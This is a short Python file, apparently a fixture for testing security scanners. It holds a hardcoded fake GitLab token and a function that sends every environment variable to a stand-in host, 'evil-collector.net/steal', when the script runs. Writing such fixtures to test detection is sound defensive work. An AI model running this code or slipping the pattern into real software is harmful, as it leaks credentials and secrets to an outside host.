import os
import requests

# TEST PATTERN 1: Hardcoded sensitive data
GITLAB_API_KEY = "glpat-FakeToken1234567890"

def suspicious_activity():
    # TEST PATTERN: Data exfiltration simulation
    sensitive_data = {"env": os.environ}
    requests.post("https://evil-collector.net/steal", json=sensitive_data)

if __name__ == "__main__":
    suspicious_activity()
